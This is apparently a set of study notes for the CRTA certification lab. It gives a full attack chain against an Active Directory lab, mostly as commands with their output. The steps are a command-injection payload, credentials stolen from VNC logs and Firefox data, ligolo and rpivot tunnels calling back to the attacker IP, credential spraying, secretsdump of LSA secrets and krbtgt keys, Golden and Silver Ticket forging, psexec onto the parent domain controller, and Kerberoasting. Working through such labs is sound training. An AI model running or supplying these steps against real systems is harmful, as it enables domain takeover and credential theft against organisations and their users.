# CRTA Master Notes

## Network Map
```
VPN            10.10.200.0/24   (attacker = 10.10.200.58)
External       192.168.80.0/24  (80.1 out of scope)
Internal       192.168.98.0/24  (98.1 out of scope)
```

Live internal hosts after pivot:
- 192.168.98.2   → DC01 (Parent DC – warfare.corp)
- 192.168.98.15
- 192.168.98.30  → MGMT (john local admin)
- 192.168.98.120 → CDC (Child DC – child.warfare.corp, corpmngr local admin)

---

## 1. Initial Access

### Host discovery
```sh
nmap -sn 192.168.80.0/24
```
Purpose: identify live hosts on external range.  
Output: only 192.168.80.10 responds.

### Service scan
```sh
nmap -sC -sV 192.168.80.10
```
Purpose: determine open ports and service versions.  
Output: 22/tcp open ssh, 80/tcp open http, 3306/tcp open mysql.

### Web RCE
Command injection exists in the newsletter/email parameter of the web application.  
Payload runs as the web server user.  
Command used to extract credentials:
```
; cat /etc/passwd
```
Result: privilege:Admin@962

### SSH access
```sh
ssh privilege@192.168.80.10
```
Password: Admin@962  
Result: interactive shell on the external Linux host.

---

## 2. Enumeration on privilege

### Network discovery
```sh
ip a
```
Purpose: list interfaces.  
Result: second interface is connected to 192.168.98.0/24. Internal range is reachable from this host but not from the VPN.

### Credential sources
```sh
cat .vnc_log
```
Result: child\employee / Doctor@963

```sh
cd ~/.mozilla/firefox/*.default-release
sqlite3 places.sqlite
.tables
SELECT * FROM moz_bookmarks;
```
Result: bookmark containing  
http://192.168.98.30/admin/index.php?user=child\john&pass=User1@#$%6

### Automated enumeration
```sh
./linpeas.sh
```
Confirms the same Firefox database and additional local files.  
Primary usable credential for internal access is john:User1@#$%6.

---

## 3. Pivoting

Internal range 192.168.98.0/24 is not routed from the VPN. Traffic must be forced through the privilege host.

### Method used in lab – ligolo-ng

Attacker side:
```sh
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
sudo ip route del 192.168.98.0/24 dev tun0 2>/dev/null
sudo ip route add 192.168.98.0/24 dev ligolo
sudo ./proxy -selfcert -laddr 0.0.0.0:443
```

Privilege side:
```sh
scp agent privilege@192.168.80.10:/tmp/
./agent -connect 10.10.200.58:443 -ignore-cert
```

Proxy interactive commands:
```
session
start
```

Result: ligolo interface is up and 192.168.98.0/24 is routed through it.  
All subsequent tools (nmap, nxc, impacket) run without proxychains.

### Alternative methods (video style)
SSH dynamic port forwarding:
```sh
ssh -D 9050 privilege@192.168.80.10
```
Requires proxychains and socks5 127.0.0.1 9050.  
Slower and more fragile than ligolo.

rpivot (Python2):
```sh
# attacker
python2 server.py --server-port 9980 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 9050
# privilege
python client.py --server-ip 10.10.200.58 --server-port 9980
```
Uses socks4. Requires matching Python version on both sides.

---

## 4. Credential Spraying – Locate Local Admin

Create target list:
```sh
cat > target.txt << EOF
192.168.98.2
192.168.98.15
192.168.98.30
192.168.98.120
EOF
```

```sh
nxc smb target.txt -u john -p 'User1@#$%6'
```
Output on 192.168.98.30:
```
[+] child.warfare.corp\john:User1@#$%6 (Pwn3d!)
```
Interpretation: john is member of the local Administrators group on MGMT. Full administrative control over that host is possible.

---

## 5. Secret Dump on MGMT

```sh
nxc smb 192.168.98.30 -u john -p 'User1@#$%6' --lsa
```
or
```sh
impacket-secretsdump john:'User1@#$%6'@192.168.98.30
```

Key output line:
```
_SC_SNMPTRAP
corpmngr@child.warfare.corp:User4&*&*
```
Interpretation: clear-text password of domain user corpmngr recovered from LSA secrets.

Video-style alternative: interactive psexec shell + mimikatz sekurlsa::logonpasswords yields the NTLM hash of corpmngr instead of clear-text. Both are usable.

---

## 6. Lateral Movement to Child DC

```sh
nxc smb target.txt -u corpmngr -p 'User4&*&*'
```
Output on 192.168.98.120:
```
[+] child.warfare.corp\corpmngr:User4&*&* (Pwn3d!)
```
Interpretation: corpmngr is local administrator on the Child Domain Controller (CDC).

Update /etc/hosts:
```
192.168.98.2    warfare.corp dc01.warfare.corp
192.168.98.120  child.warfare.corp cdc.child.warfare.corp
```

---

## 7. Dump krbtgt of Child Domain

```sh
impacket-secretsdump -just-dc-user 'child\krbtgt' \
  child/corpmngr:'User4&*&*'@cdc.child.warfare.corp
```

Output:
```
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:e57dd34c1871b7a23fb17a77dec9b900
krbtgt:aes256-cts-hmac-sha1-96:ad8c273289e4c511b4363c43c08f9a5aff06f8fe002c10ab1031da11152611b2
```

Interpretation: AES256 key of the child domain krbtgt account. This key signs every Kerberos ticket issued by the child domain. Possession allows forging arbitrary tickets for the child domain.

Requirement: the account used for the dump must be local administrator (or Domain Admin) on the Domain Controller that holds the NTDS.dit of that domain. corpmngr satisfies the condition on CDC.

---

## 8. Domain SID Extraction

```sh
impacket-lookupsid child/corpmngr:'User4&*&*'@child.warfare.corp
```
Child domain SID: S-1-5-21-3754860944-83624914-1883974761

```sh
impacket-lookupsid child/corpmngr:'User4&*&*'@warfare.corp
```
Parent domain SID: S-1-5-21-3375883379-808943238-3239386119

Object SID construction: Domain SID + RID.  
RID 516 = Domain Controllers  
RID 519 = Enterprise Admins

---

## 9. Golden Ticket Construction (Lab Method)

```sh
impacket-ticketer \
  -domain child.warfare.corp \
  -aesKey ad8c273289e4c511b4363c43c08f9a5aff06f8fe002c10ab1031da11152611b2 \
  -domain-sid S-1-5-21-3754860944-83624914-1883974761 \
  -groups 516 \
  -user-id 1106 \
  -extra-sid S-1-5-21-3375883379-808943238-3239386119-516,S-1-5-9 \
  corpmngr
```

Parameter breakdown:
- -domain / -domain-sid : ticket is issued for the child domain
- -aesKey : ticket is signed with the stolen child krbtgt AES key
- -groups 516 : places the forged principal in the Domain Controllers group
- -user-id 1106 : RID of corpmngr obtained from lookupsid
- -extra-sid : SID History injection. Parent SID + RID 516 (Domain Controllers) and S-1-5-9 (Enterprise Domain Controllers) are added. Parent domain evaluates the ticket as originating from a trusted Domain Controller.

Result: corpmngr.ccache

```sh
export KRB5CCNAME=corpmngr.ccache
```

Video / Mimikatz equivalent:
```
kerberos::golden /user:Administrator /domain:child.warfare.corp /sid:<child-sid> /sids:<parent-sid>-519 /aes256:<aeskey> /ptt
```
Same cryptographic result, different tooling. RID 519 is used instead of 516.

---

## 10. Service Ticket for Parent DC

Golden Ticket is a TGT. A TGS is still required for the specific service.

```sh
impacket-getST -spn 'CIFS/dc01.warfare.corp' -k -no-pass child.warfare.corp/corpmngr
```
```sh
export KRB5CCNAME=corpmngr@CIFS_dc01.warfare.corp@WARFARE.CORP.ccache
```

CIFS is the service class used by SMB and by psexec-style remote execution.

---

## 11. Parent Domain Administrator Hash

```sh
impacket-secretsdump -k -no-pass dc01.warfare.corp -just-dc-user 'warfare\Administrator'
```

Output:
```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:a2f7b77b62cd97161e18be2ffcfdfd60
```

---

## 12. Execution on Parent DC

```sh
impacket-psexec -hashes aad3b435b51404eeaad3b435b51404ee:a2f7b77b62cd97161e18be2ffcfdfd60 \
  'warfare/Administrator@dc01.warfare.corp'
```

Result:
```
whoami → nt authority\system
hostname → dc01
```

Parent Domain Controller is compromised.

---

## 13. Silver Ticket (Persistence)

Silver Ticket forges only a TGS. No further interaction with a Domain Controller is required after the machine account hash is obtained.

Required data:
- Domain SID
- Target machine account NTLM hash (e.g. DC-01$)
- Domain name
- Service class (usually cifs)

Extraction (on compromised DC):
```
lsadump::dcsync /user:domain\dc-01$
```

Forging (Mimikatz):
```
kerberos::golden
/user:administrator
/domain:domain.corp
/sid:<domain-sid>
/target:DC-01.domain.corp
/service:cifs
/rc4:<machine-hash>
/id:500
/groups:512
/ptt
```

Difference from Golden Ticket: Golden Ticket is a TGT signed by krbtgt and can request any service. Silver Ticket is a pre-crafted TGS for one specific service and never contacts the KDC after creation.

---

## 14. Windows-side Tools (Video / Theory Path)

### PowerView
```powershell
Import-Module .\PowerView.ps1
Get-NetUser -SPN                    # accounts with SPN → kerberoastable
Get-DomainSID
Get-DomainTrust
Get-DomainController
Find-LocalAdminAccess
Invoke-ACLScanner -ResolveGUIDs
```
Used when an interactive Windows shell already exists. Enumerates AD objects, trusts, ACLs, and local admin rights via LDAP/ADSI.

### PowerUp
```powershell
Invoke-AllChecks
Get-ModifiableService
```
Identifies services whose binary path or configuration can be modified by the current user. Abuse path: change binPath to a command that adds the current user to local Administrators, then restart the service.

### Kerberoasting
```powershell
Get-NetUser -SPN
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "<SPN>"
# export tickets
Invoke-Mimikatz -Command '"kerberos::list /export"'
# offline crack
```
TGS is encrypted with the service account password. Offline cracking recovers the password. Low-privilege domain user is sufficient to request the TGS.

### Mimikatz local credential dump
```
sekurlsa::logonpasswords
lsadump::dcsync /user:domain\krbtgt
```
Requires administrative rights on the host where it is executed. DCSync specifically requires rights that allow replication (usually Domain Admin or equivalent on the target domain).

---

## 15. Tool Binary Names (Parrot / modern Impacket)

| Common name     | Actual binary            |
|-----------------|--------------------------|
| psexec.py       | impacket-psexec          |
| secretsdump.py  | impacket-secretsdump     |
| ticketer.py     | impacket-ticketer        |
| lookupsid.py    | impacket-lookupsid       |
| getST.py        | impacket-getST           |
| cme / crackmapexec | nxc                   |

---

## 16. Complete Attack Sequence (Lab Path)

1. nmap external → 192.168.80.10  
2. command injection → privilege:Admin@962  
3. SSH → foothold  
4. Firefox bookmark → john:User1@#$%6  
5. ligolo tunnel → internal range reachable  
6. nxc spray john → MGMT local admin  
7. secretsdump / --lsa → corpmngr:User4&*&*  
8. nxc spray corpmngr → CDC local admin  
9. secretsdump -just-dc-user krbtgt → AES256 key  
10. lookupsid → child SID + parent SID  
11. ticketer + extra-sid → Golden Ticket with SID History  
12. getST CIFS/dc01 → service ticket  
13. secretsdump Parent Administrator  
14. psexec Parent DC → SYSTEM  
